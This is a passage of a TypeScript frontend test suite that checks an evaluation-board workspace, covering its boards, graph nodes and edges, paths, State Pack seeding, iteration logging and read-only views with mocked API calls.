    const remove = screen.getByRole("button", { name: "Remove repo example/payments, topic/ui" });
    fireEvent.change(model, { target: { value: "Submitted harness" } });
    fireEvent.change(screen.getByLabelText("Summary"), { target: { value: "First iteration" } });
    fireEvent.click(screen.getByRole("button", { name: "Log iteration" }));
    await waitFor(() => expect(remove).toBeEnabled());

    const input = screen.getByLabelText(field) as HTMLInputElement | HTMLSelectElement;
    const saved = input.value;
    fireEvent.change(input, { target: { value: field === "Model / Harness" ? "Temporary harness" : "pass" } });
    expect(remove).toBeDisabled();
    fireEvent.change(input, { target: { value: saved } });
    expect(remove).toBeEnabled();
    expect(screen.queryByRole("button", { name: "Discard iteration draft" })).not.toBeInTheDocument();
  });

  it("keeps the request and write lock on the submitted board when switching boards", { timeout: 1000 }, async () => {
    const first = sampleBoard();
    const second = sampleBoard({ id: "alerts-eval", name: "Alerts Eval", repos: [] });
    const read = vi.mocked(eddClient.fetchEddBoard).mockImplementation(async (id) => id === second.id ? second : first);
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({ boards: [first, second] });
    const scanResult = Promise.withResolvers<EddBoard>();
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockReturnValue(scanResult.promise);
    const { client } = renderWorkspace({ view: "paths" });

    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));
    expect(await panel.findByText("Updating repositories…")).toBeVisible();
    expect(screen.getByLabelText("Path name")).toBeDisabled();
    const picker = screen.getByLabelText("EDD board");
    fireEvent.change(picker, { target: { value: second.id } });
    expect(await screen.findByLabelText("Path name")).toBeEnabled();
    fireEvent.change(picker, { target: { value: first.id } });
    expect(await screen.findByLabelText("Path name")).toBeDisabled();

    const updated = sampleBoard({ repos: [ATTACHED_REPO] });
    read.mockImplementation(async (id) => id === second.id ? second : updated);
    await act(async () => scanResult.resolve(updated));
    expect(await screen.findByText("1 discovered item")).toBeVisible();
    expect(scan).toHaveBeenCalledExactlyOnceWith(first.id, { repo_source_id: REPO_SOURCE_ID });
    expect(screen.getByLabelText("Path name")).toBeEnabled();
    fireEvent.change(picker, { target: { value: second.id } });
    expect(await screen.findByText("No repositories attached.")).toBeVisible();
    expect(client.getQueryData(eddKeys.board(USER_ID, second.id))).toEqual(second);
  });

  it("shows unavailable state when refinement is not configured", async () => {
    vi.mocked(statusClient.fetchRefinementStatus).mockResolvedValue({ configured: false });
    const listSpy = vi.mocked(eddClient.fetchEddBoards);

    renderWorkspace();

    expect(await screen.findByText("Refinement is not switched on yet.")).toBeVisible();
    expect(listSpy).not.toHaveBeenCalled();
  });

  it("supports creating and deleting boards and keeps URL query params in sync", async () => {
    const user = userEvent.setup();
    const created = sampleBoard({ id: "alerts-eval", name: "Alerts Eval" });
    const createSpy = vi.spyOn(eddClient, "createEddBoard").mockResolvedValue(created);
    const deleteSpy = vi.spyOn(eddClient, "deleteEddBoard").mockResolvedValue({ deleted: "alerts-eval" });

    renderWorkspace();
    await screen.findByLabelText("Node label for agent-1");

    await user.click(screen.getByRole("button", { name: "Seed First" }));
    expect(window.location.search).toContain("view=seed");
    const views = within(screen.getByRole("group", { name: "EDD views" }));
    for (const view of views.getAllByRole("button")) expect(view).toHaveClass("font-bold");
    expect(views.getAllByRole("button", { pressed: true }).map((view) => view.textContent)).toEqual(["Seed First"]);
    expect(window.location.search).toContain("section=edd");

    await user.click(screen.getByRole("button", { name: "New board" }));
    const dialog = screen.getByRole("dialog", { name: "New EDD board" });
    await user.type(within(dialog).getByLabelText("Name"), "Alerts Eval");
    await user.type(within(dialog).getByLabelText("Board ID (optional)"), "alerts-eval");
    await user.click(within(dialog).getByRole("button", { name: /ReAct \/ Tool-Loop Agent/ }));
    await user.click(within(dialog).getByRole("button", { name: "Create board" }));

    await waitFor(() => {
      expect(createSpy).toHaveBeenCalledWith({
        id: "alerts-eval",
        name: "Alerts Eval",
        goal: "",
        template_id: "react_loop",
        template_repo: null,
      });
    });
    expect(window.location.search).toContain("board=alerts-eval");

    await user.click(screen.getByRole("button", { name: "Delete board" }));
    const confirm = screen.getByRole("dialog", { name: "Delete board confirmation" });
    await user.click(within(confirm).getByRole("button", { name: "Confirm delete" }));

    await waitFor(() => expect(deleteSpy).toHaveBeenCalledWith("alerts-eval"));
  });

  it("edits paths, starter templates, and node chips and saves via updateEddBoard", async () => {
    const user = userEvent.setup();
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...sampleBoard(),
      ...next,
      updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    await user.click(screen.getByRole("button", { name: "Failure Recovery" }));
    const chip = screen.getAllByRole("button", { name: "Billing DB" })[0]!;
    await user.click(chip);
    await user.click(screen.getByRole("button", { name: "Save paths" }));

    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedBoard = updateSpy.mock.calls[0]![1];
    const savedPaths = savedBoard.paths as Array<{ category: string; involved_node_ids: string[] }>;
    expect(savedPaths).toHaveLength(2);
    expect(savedPaths[0]!.involved_node_ids).toContain("stripe-db");
    expect(savedPaths[1]!.category).toBe("failure_recovery");
    expect(await screen.findByText("Paths saved.")).toBeVisible();
  });

  it("omits sticky notes in Seed First and saves contextual seed fields", async () => {
    const user = userEvent.setup();
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...sampleBoard(),
      ...next,
      updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace({ view: "seed" });
    await screen.findByText("Billing DB");

    expect(screen.queryByText("Architecture Note")).not.toBeInTheDocument();
    await user.selectOptions(screen.getByLabelText("Seed strategy for Checkout Agent"), "state_pack");
    await user.type(screen.getByLabelText("State Pack ID"), "pack_abc123");
    await user.click(screen.getByRole("button", { name: "Save seeding" }));

    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const nodes = (updateSpy.mock.calls[0]![1].graph as { nodes: Array<{ id: string; seed_strategy?: string; state_pack_id?: string | null }> }).nodes;
    expect(nodes.find((node) => node.id === "agent-1")).toMatchObject({
      seed_strategy: "state_pack",
      state_pack_id: "pack_abc123",
    });
    expect(await screen.findByText("Seeding settings saved.")).toBeVisible();
  });

  it("picks saved State Packs from Eval library, supports pagination and retry, and preserves custom IDs", /** Verify H4 saved State Pack picker and manual fallback. */ async () => {
    const user = userEvent.setup();
    const pack1 = {
      section: "state-packs" as const, id: "pack_orders_v1", name: "Orders staging snapshot", description: "",
      source: { kind: "state_pack" }, updatedAt: "2027-01-01T01:00:00Z", revision: "a".repeat(64),
      fileCount: 6, totalBytes: 2048, availability: "ready", actions: ["pull", "delete"],
    };
    const pack2 = {
      section: "state-packs" as const, id: "pack_billing_v2", name: "pack_billing_v2", description: "",
      source: { kind: "state_pack" }, updatedAt: "2027-01-01T00:30:00Z", revision: "b".repeat(64),
      fileCount: 5, totalBytes: 1024, availability: "missing", actions: ["pull", "delete"],
    };
    const counts = { "eval-plans": 0, edd: 0, "state-packs": 2, "eval-builds": 0, total: 2 };
    const listSpy = vi.mocked(refinementClient.fetchEvalArtifacts)
      .mockRejectedValueOnce(new DatasetRequestError("Temporarily unavailable", 503))
      .mockResolvedValueOnce({ items: [pack1], counts, next: "cursor-2" })
      .mockResolvedValueOnce({ items: [pack2], counts, next: null });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned", seed_strategy: "state_pack", state_pack_id: "pack_custom_local" },
        ],
        edges: [],
      },
    }));
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...sampleBoard(), ...next, updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace({ view: "seed" });
    expect(await screen.findByText("Refinement is unavailable. Try again later.")).toBeVisible();
    expect(screen.getByLabelText("State Pack ID")).toHaveValue("pack_custom_local");

    await user.click(screen.getByRole("button", { name: "Retry" }));
    const picker = await screen.findByLabelText("Saved State Pack for Checkout Agent");
    expect(await within(picker).findByRole("option", { name: "Orders staging snapshot (pack_orders_v1)" })).toBeInTheDocument();
    expect(screen.getByLabelText("State Pack ID")).toHaveValue("pack_custom_local");

    await user.click(screen.getByRole("button", { name: "Load more saved packs" }));
    expect(await within(picker).findByRole("option", { name: "pack_billing_v2 (unavailable)" })).toBeInTheDocument();
    expect(listSpy).toHaveBeenLastCalledWith({ section: "state-packs" }, "cursor-2", expect.any(AbortSignal));

    await user.selectOptions(picker, "pack_orders_v1");
    expect(screen.getByLabelText("State Pack ID")).toHaveValue("pack_orders_v1");
    await user.click(screen.getByRole("button", { name: "Save seeding" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedNodes = (updateSpy.mock.calls[0]![1].graph as { nodes: Array<{ id: string; state_pack_id?: string }> }).nodes;
    expect(savedNodes.find((node) => node.id === "agent-1")).toMatchObject({ state_pack_id: "pack_orders_v1" });
  });

  it("renders all 5 stage briefs, logs an iteration, and shows journal newest first without analyze-local form", async () => {
    const user = userEvent.setup();
    const briefSpy = vi.spyOn(eddClient, "previewEddBrief").mockResolvedValue({
      board_id: "payments-eval",
      stage: "seed_world",
      title: "Seed World Brief",
      summary: "Seed before coding",
      markdown: "## Steps\n\n- Seed billing DB",
    });
    const iterSpy = vi.spyOn(eddClient, "logEddIteration").mockResolvedValue(sampleBoard({
      iterations: [
        ...(sampleBoard().iterations as object[]),
        { id: "iter-3", version: 3, phase: "refine", model_used: "Frontier", summary: "Added idempotency", created_at: "2027-01-01T03:00:00Z" },
      ],
    }));

    renderWorkspace({ view: "agent" });
    const stageSection = await screen.findByRole("region", { name: "Stage briefs" });
    expect(within(stageSection).getAllByRole("button", { name: "Open brief" })).toHaveLength(5);
    expect(screen.queryByText(/Harbor job/i)).not.toBeInTheDocument();

    const journal = screen.getByRole("region", { name: "Iteration journal" });
    const versions = within(journal).getAllByText(/^v\d+$/).map((node) => node.textContent);
    expect(versions).toEqual(["v2", "v1"]);

    await user.click(within(stageSection).getAllByRole("button", { name: "Open brief" })[0]!);
    const briefDialog = await screen.findByRole("dialog", { name: "Stage brief preview" });
    expect(await within(briefDialog).findByText("Seed billing DB")).toBeVisible();
    expect(briefSpy).toHaveBeenCalledWith("payments-eval", "seed_world");
    await user.click(within(briefDialog).getByRole("button", { name: "Close brief modal" }));

    const logSection = screen.getByRole("region", { name: "Log iteration" });
    await user.type(within(logSection).getByLabelText("Summary"), "Added idempotency");
    await user.click(within(logSection).getByRole("button", { name: "Log iteration" }));

    await waitFor(() => {
      expect(iterSpy).toHaveBeenCalledWith("payments-eval", expect.objectContaining({
        summary: "Added idempotency",
        phase: "run_eval",
      }));
    });
    expect(await within(journal).findByText("v3")).toBeVisible();
  });

  it("keeps read and preview controls open for read-only identities while hiding mutation controls", async () => {
    const user = userEvent.setup();
    vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({
      ok: true,
      verdict: "ready",
      summary: { blockers: 0, warnings: 0 },
      checks: [],
    });
    vi.spyOn(eddClient, "previewEddScaffold").mockResolvedValue({
      port_base: 18100,
      total_bytes: 2048,
      files: ["docker-compose.yaml", "SEED_AGENT_PROMPT.md"],
      file_sizes: { "docker-compose.yaml": 1024, "SEED_AGENT_PROMPT.md": 1024 },
      services: [{ service_name: "billing-db", backing: "postgres", container_port: 5432, host_port: null, seed_ready: true }],
      validation: { verdict: "ready", checks: [] },
      seed_prompt_markdown: "# Seed Prompt\n\nStart billing-db first.",
    });

    renderWorkspace({ canWrite: false, view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    expect(screen.queryByRole("button", { name: "New board" })).not.toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Delete board" })).not.toBeInTheDocument();
    expect(screen.queryByRole("button", { name: "Save paths" })).not.toBeInTheDocument();

    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    const dialog = await screen.findByRole("dialog", { name: "Validate and Compose Preview" });
    expect(await within(dialog).findByText("docker-compose.yaml")).toBeVisible();
    expect(within(dialog).queryByText(/se eval pull/)).not.toBeInTheDocument();
    expect(within(dialog).getByText("Save this board to the Eval library first to get a revision-pinned CLI pull command.")).toBeVisible();
    expect(within(dialog).getByText("Start billing-db first.")).toBeVisible();

    await user.click(within(dialog).getByRole("button", { name: "Save to library" }));
    expect(await screen.findByRole("dialog", { name: "Save to library" })).toBeVisible();
  });

  it("shows the revision-pinned CLI pull command in Validate & Compose once saved to library", /** Verify H5 CLI pull command appears after save. */ async () => {
    const user = userEvent.setup();
    const savedRevision = "a".repeat(64);
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({
      eval_artifact: { section: "edd", id: "payments-eval", revision: savedRevision, saved_at: "2027-01-01T01:00:00Z", file_count: 4, total_bytes: 2048 },
    }));
    vi.spyOn(eddClient, "validateEddBoard").mockResolvedValue({
      ok: true, verdict: "ready", summary: { blockers: 0, warnings: 0 }, checks: [],
    });
    vi.spyOn(eddClient, "previewEddScaffold").mockResolvedValue({
      port_base: 18100, total_bytes: 2048, files: ["docker-compose.yaml"],
      file_sizes: { "docker-compose.yaml": 2048 }, services: [],
      validation: { verdict: "ready", checks: [] }, seed_prompt_markdown: "",
    });

    renderWorkspace({ canWrite: false });
    await screen.findByLabelText("Node label for agent-1");
    await user.click(screen.getByRole("button", { name: "Validate & Compose" }));
    const dialog = await screen.findByRole("dialog", { name: "Validate and Compose Preview" });
    const command = `se eval pull 'edd' 'payments-eval' --revision '${savedRevision}'`;
    expect(await within(dialog).findByText(command)).toBeVisible();
    expect(within(dialog).getByRole("link", { name: "Open saved artifact" })).toHaveAttribute(
      "href",
      "/tasks?section=eval-library&view=artifacts&artifactSection=edd&artifact=payments-eval",
    );

    const writeText = vi.spyOn(navigator.clipboard, "writeText").mockResolvedValue(undefined);
    await user.click(within(dialog).getByRole("button", { name: "Copy command" }));
    expect(writeText).toHaveBeenCalledWith(command);
  });

  it("edits, adds, deletes, and saves Board nodes and edges and cascades removed node edges and path refs", async () => {
    const user = userEvent.setup();
    const boardWithRefs = () => sampleBoard({
      paths: [
        {
          id: "path-1",
          name: "Primary checkout",
          category: "core_workflow",
          status: "draft",
          trigger: "POST /checkout",
          expected_behavior: "Charges once",
          failure_probes: "Duplicate webhook",
          involved_node_ids: ["agent-1", "stripe-db"],
        },
      ],
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(boardWithRefs());
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...boardWithRefs(), ...next, updated_at: "2027-01-01T02:00:00Z",
    }));

    renderWorkspace({ view: "board" });
    const nodesRegion = await screen.findByRole("region", { name: "Board nodes" });
    const edgesRegion = screen.getByRole("region", { name: "Board edges" });
    expect(within(nodesRegion).getByDisplayValue("Checkout Agent")).toBeVisible();
    expect(within(edgesRegion).getByDisplayValue("queries invoices")).toBeVisible();

    await user.click(screen.getByRole("button", { name: "Add node" }));
    const newNodeInput = await within(nodesRegion).findByDisplayValue("New component");
    await user.clear(newNodeInput);
    await user.type(newNodeInput, "Webhook Worker");

    await user.click(screen.getByRole("button", { name: "Add edge" }));
    expect(within(edgesRegion).getAllByLabelText(/^Label for edge /)).toHaveLength(2);

    await user.click(within(nodesRegion).getByRole("button", { name: "Delete node Billing DB" }));
    expect(within(edgesRegion).queryByDisplayValue("queries invoices")).not.toBeInTheDocument();

    await user.click(screen.getByRole("button", { name: "Save board" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedBody = updateSpy.mock.calls[0]![1];
    const savedGraph = savedBody.graph as {
      nodes: Array<{ id: string; label: string }>;
      edges: Array<{ id: string; source: string; target: string }>;
    };
    const savedPaths = savedBody.paths as Array<{ id: string; involved_node_ids: string[] }>;
    expect(savedGraph.nodes.some((node) => node.label === "Webhook Worker")).toBe(true);
    expect(savedGraph.nodes.some((node) => node.id === "stripe-db")).toBe(false);
    expect(savedGraph.edges.some((edge) => edge.target === "stripe-db")).toBe(false);
    expect(savedPaths[0]!.involved_node_ids).toEqual(["agent-1"]);
    expect(await screen.findByText("Board saved.")).toBeVisible();

    // Deleting a node in Board then saving from Seed First also cascades edges and path refs.
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(boardWithRefs());
    await user.click(within(nodesRegion).getByRole("button", { name: "Delete node Checkout Agent" }));
    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.click(screen.getByRole("button", { name: "Save seeding" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(2));
    const seedSaved = updateSpy.mock.calls[1]![1];
    expect((seedSaved.graph as { edges: Array<{ source: string }> }).edges.some((edge) => edge.source === "agent-1")).toBe(false);
    expect((seedSaved.paths as Array<{ involved_node_ids: string[] }>)[0]!.involved_node_ids).toEqual(["stripe-db"]);
  });

  it("edits fallback-id edges, restores unsaved path refs on discarded node deletion, and locks paths during deleting board saves", async () => {
    const user = userEvent.setup();
    const boardWithFallbackEdge = () => sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned" },
          { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox" },
        ],
        edges: [
          { source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "legacy link" },
          "raw-passthrough-edge",
        ],
      },
      paths: [
        { id: "path-1", name: "Primary checkout", category: "core_workflow", status: "draft", involved_node_ids: ["agent-1"] },
      ],
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(boardWithFallbackEdge());
    let finishSave!: (board: EddBoard) => void;
    let finishBoardSave!: (board: EddBoard) => void;
    let finishPathsSave!: (board: EddBoard) => void;
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard")
      .mockImplementationOnce(async (_id, next) => ({ ...boardWithFallbackEdge(), ...next }))
      .mockImplementationOnce(() => new Promise<EddBoard>((resolve) => { finishSave = resolve; }))
      .mockImplementationOnce(() => new Promise<EddBoard>((resolve) => { finishBoardSave = resolve; }))
      .mockImplementationOnce(() => new Promise<EddBoard>((resolve) => { finishPathsSave = resolve; }));

    renderWorkspace({ view: "paths" });
    await screen.findByDisplayValue("Primary checkout");

    // Create an unsaved path draft referencing stripe-db.
    await user.click(screen.getByRole("button", { name: "Billing DB" }));
    expect(screen.getByRole("button", { name: "Billing DB" })).toHaveAttribute("aria-pressed", "true");

    // Switch to Board, edit the id-less edge (edge-0), and save -> normalized id & updated label are persisted.
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    const edgesRegion = await screen.findByRole("region", { name: "Board edges" });
    const edgeLabel = within(edgesRegion).getByDisplayValue("legacy link");
    await user.clear(edgeLabel);
    await user.type(edgeLabel, "updated legacy link");
    await user.click(screen.getByRole("button", { name: "Save board" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedEdges = (updateSpy.mock.calls[0]![1].graph as { edges: unknown[] }).edges;
    expect(savedEdges).toEqual([
      expect.objectContaining({ id: "edge-0", label: "updated legacy link" }),
      "raw-passthrough-edge",
    ]);

    // Deleting Billing DB then discarding Board must leave the unsaved path reference intact.
    const nodesRegion = screen.getByRole("region", { name: "Board nodes" });
    await user.click(within(nodesRegion).getByRole("button", { name: "Delete node Billing DB" }));
    await user.click(screen.getByRole("button", { name: "Discard" }));
    await user.click(screen.getByRole("button", { name: /^Paths & Probes\b/ }));
    expect(await screen.findByRole("button", { name: "Billing DB" })).toHaveAttribute("aria-pressed", "true");

    // Deleting Billing DB and saving locks Paths & Probes controls and preserves non-object passthrough edges.
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    await user.click(within(await screen.findByRole("region", { name: "Board nodes" })).getByRole("button", { name: "Delete node Billing DB" }));
    await user.click(screen.getByRole("button", { name: "Save board" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(2));
    expect((updateSpy.mock.calls[1]![1].graph as { edges: unknown[] }).edges).toEqual(["raw-passthrough-edge"]);

    await user.click(screen.getByRole("button", { name: /^Paths & Probes\b/ }));
    expect(await screen.findByLabelText("Path name")).toBeDisabled();
    expect(screen.getByRole("button", { name: "Saving…" })).toBeDisabled();

    await act(async () => { finishSave(boardWithFallbackEdge()); });
    await waitFor(() => expect(screen.getByLabelText("Path name")).toBeEnabled());

    // An overlapping paths save finishing before a pending non-deleting board save must keep Board locked.
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    const boardNodes = await screen.findByRole("region", { name: "Board nodes" });
    const nodeLabel = within(boardNodes).getByDisplayValue("Checkout Agent");
    await user.clear(nodeLabel);
    await user.type(nodeLabel, "Checkout Agent v2");
    await user.click(screen.getByRole("button", { name: "Save board" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(3));

    await user.click(screen.getByRole("button", { name: /^Paths & Probes\b/ }));
    const pathName = await screen.findByLabelText("Path name");
    await user.clear(pathName);
    await user.type(pathName, "Primary checkout v2");
    await user.click(screen.getByRole("button", { name: "Save paths" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(4));

    await act(async () => { finishPathsSave(boardWithFallbackEdge()); });
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    const lockedNodes = await screen.findByRole("region", { name: "Board nodes" });
    expect(within(lockedNodes).getByDisplayValue("Checkout Agent v2")).toBeDisabled();

    await act(async () => { finishBoardSave(boardWithFallbackEdge()); });
    await waitFor(() => expect(within(screen.getByRole("region", { name: "Board nodes" })).getByDisplayValue("Checkout Agent")).toBeEnabled());
  });

  it("keeps later id-less edge identities stable after deleting an earlier id-less edge and prunes dangling edges when Seed First discards added nodes", async () => {
    const user = userEvent.setup();
    const threeIdlessEdgesBoard = () => sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned" },
          { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox" },
        ],
        edges: [
          { source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "first legacy edge" },
          { source: "stripe-db", target: "agent-1", kind: "calls_tool", label: "second legacy edge" },
          { source: "agent-1", target: "stripe-db", kind: "calls_tool", label: "third untouched edge" },
        ],
      },
    });
    let persisted = threeIdlessEdgesBoard();
    vi.mocked(eddClient.fetchEddBoard).mockImplementation(async () => persisted);
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => {
      persisted = { ...persisted, ...next };
      return persisted;
    });

    renderWorkspace({ view: "board" });
    const edgesRegion = await screen.findByRole("region", { name: "Board edges" });
    await user.click(within(edgesRegion).getByRole("button", { name: "Delete edge first legacy edge" }));
    const secondLabel = within(edgesRegion).getByDisplayValue("second legacy edge");
    await user.clear(secondLabel);
    await user.type(secondLabel, "kept second edge");
    await user.click(screen.getByRole("button", { name: "Save board" }));

    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedEdges = (updateSpy.mock.calls[0]![1].graph as { edges: Array<Record<string, unknown>> }).edges;
    expect(savedEdges).toEqual([
      expect.objectContaining({ id: "edge-1", source: "stripe-db", target: "agent-1", label: "kept second edge" }),
      expect.objectContaining({ id: "edge-2", source: "agent-1", target: "stripe-db", label: "third untouched edge" }),
    ]);

    // Deleting the saved second edge after reload must leave the untouched third edge intact.
    await user.click(within(screen.getByRole("region", { name: "Board edges" })).getByRole("button", { name: "Delete edge kept second edge" }));
    expect(within(screen.getByRole("region", { name: "Board edges" })).getByDisplayValue("third untouched edge")).toBeVisible();
    await user.click(screen.getByRole("button", { name: "Discard" }));

    // Add a new node and a new edge pointing to it, then discard nodes in Seed First.
    await user.click(screen.getByRole("button", { name: "Add node" }));
    await user.click(screen.getByRole("button", { name: "Add edge" }));
    const addedEdgeTargets = within(screen.getByRole("region", { name: "Board edges" })).getAllByLabelText(/^Target for edge /);
    const addedEdgeTarget = addedEdgeTargets[addedEdgeTargets.length - 1]!;
    const newNodeOption = Array.from(addedEdgeTarget.querySelectorAll("option")).find((opt) => opt.textContent === "New component");
    expect(newNodeOption).toBeDefined();
    await user.selectOptions(addedEdgeTarget, newNodeOption!.value);

    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.click(screen.getByRole("button", { name: "Discard" }));
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    expect(within(await screen.findByRole("region", { name: "Board edges" })).getAllByLabelText(/^Label for edge /)).toHaveLength(2);
    expect(screen.queryByRole("button", { name: "Discard" })).not.toBeInTheDocument();
  });

  it("avoids colliding fallback edge IDs with existing, passthrough, or duplicate explicit edge IDs on save", async () => {
    const user = userEvent.setup();
    const collidingBoard = sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned" },
          { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox" },
        ],
        edges: [
          { id: "edge-0", note: "passthrough non-renderable" },
          { source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "idless first" },
          { id: "dup-edge", source: "stripe-db", target: "agent-1", kind: "calls_tool", label: "dup first" },
          { id: "dup-edge", source: "agent-1", target: "stripe-db", kind: "calls_tool", label: "dup second" },
        ],
      },
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(collidingBoard);
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...collidingBoard, ...next,
    }));

    renderWorkspace({ view: "board" });
    const edgesRegion = await screen.findByRole("region", { name: "Board edges" });
    const firstLabel = within(edgesRegion).getByDisplayValue("idless first");
    await user.clear(firstLabel);
    await user.type(firstLabel, "idless renamed");
    const dupSecondLabel = within(edgesRegion).getByDisplayValue("dup second");
    await user.clear(dupSecondLabel);
    await user.type(dupSecondLabel, "dup second edited");
    await user.click(screen.getByRole("button", { name: "Save board" }));

    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const savedEdges = (updateSpy.mock.calls[0]![1].graph as { edges: Array<Record<string, unknown>> }).edges;
    expect(savedEdges).toEqual([
      { id: "edge-0", note: "passthrough non-renderable" },
      expect.objectContaining({ id: "edge-1", label: "idless renamed" }),
      expect.objectContaining({ id: "dup-edge", label: "dup first" }),
      expect.objectContaining({ id: "edge-2", label: "dup second edited" }),
    ]);
  });

  it("drops a saved edge retargeted to a deleted node on save from both Board and Seed First, and preserves edits if node deletion is discarded", async () => {
    const user = userEvent.setup();
    const threeNodeBoard = () => sampleBoard({
      graph: {
        nodes: [
          { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned" },
          { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox" },
          { id: "worker-1", label: "Retry Worker", kind: "distributed_system", runtime_mode: "planned" },
        ],
        edges: [
          { id: "edge-retarget", source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "retargeted link" },
        ],
      },
    });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(threeNodeBoard());
    const updateSpy = vi.spyOn(eddClient, "updateEddBoard").mockImplementation(async (_id, next) => ({
      ...threeNodeBoard(), ...next,
    }));

    const { unmount } = renderWorkspace({ view: "board" });
    const edgesRegion = await screen.findByRole("region", { name: "Board edges" });
    await user.selectOptions(within(edgesRegion).getByLabelText("Target for edge edge-retarget"), "worker-1");
    await user.click(within(screen.getByRole("region", { name: "Board nodes" })).getByRole("button", { name: "Delete node Retry Worker" }));

    // Edge retargeted to deleted Retry Worker is pruned in Board rather than reverting to Billing DB.
    expect(within(screen.getByRole("region", { name: "Board edges" })).queryByLabelText("Target for edge edge-retarget")).not.toBeInTheDocument();

    // Discarding only the node deletion in Seed First restores Retry Worker and keeps the retargeted edge draft.
    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.click(screen.getByRole("button", { name: "Discard" }));
    await user.click(screen.getByRole("button", { name: /^Board\b/ }));
    expect(within(await screen.findByRole("region", { name: "Board edges" })).getByLabelText("Target for edge edge-retarget")).toHaveValue("worker-1");

    // Re-deleting Retry Worker and saving from Board drops both Retry Worker and edge-retarget.
    await user.click(within(screen.getByRole("region", { name: "Board nodes" })).getByRole("button", { name: "Delete node Retry Worker" }));
    await user.click(screen.getByRole("button", { name: "Save board" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(1));
    const boardSaveGraph = updateSpy.mock.calls[0]![1].graph as { nodes: Array<{ id: string }>; edges: Array<{ id: string }> };
    expect(boardSaveGraph.nodes.map((node) => node.id)).toEqual(["agent-1", "stripe-db"]);
    expect(boardSaveGraph.edges).toEqual([]);
    unmount();

    // Repeat the same retarget + delete and save from Seed First.
    renderWorkspace({ view: "board" });
    const edgesRegion2 = await screen.findByRole("region", { name: "Board edges" });
    await user.selectOptions(within(edgesRegion2).getByLabelText("Target for edge edge-retarget"), "worker-1");
    await user.click(within(screen.getByRole("region", { name: "Board nodes" })).getByRole("button", { name: "Delete node Retry Worker" }));
    await user.click(screen.getByRole("button", { name: "Seed First" }));
    await user.click(screen.getByRole("button", { name: "Save seeding" }));
    await waitFor(() => expect(updateSpy).toHaveBeenCalledTimes(2));
    const seedSaveGraph = updateSpy.mock.calls[1]![1].graph as { nodes: Array<{ id: string }>; edges: Array<{ id: string }> };
    expect(seedSaveGraph.nodes.map((node) => node.id)).toEqual(["agent-1", "stripe-db"]);
    expect(seedSaveGraph.edges).toEqual([]);
  });

  it("preserves a retargeted edge when saving a node deletion from Seed First", async () => {
    const user = userEvent.setup();
    const threeNodeBoard = () => sampleBoard({
      graph: {
        nodes: [
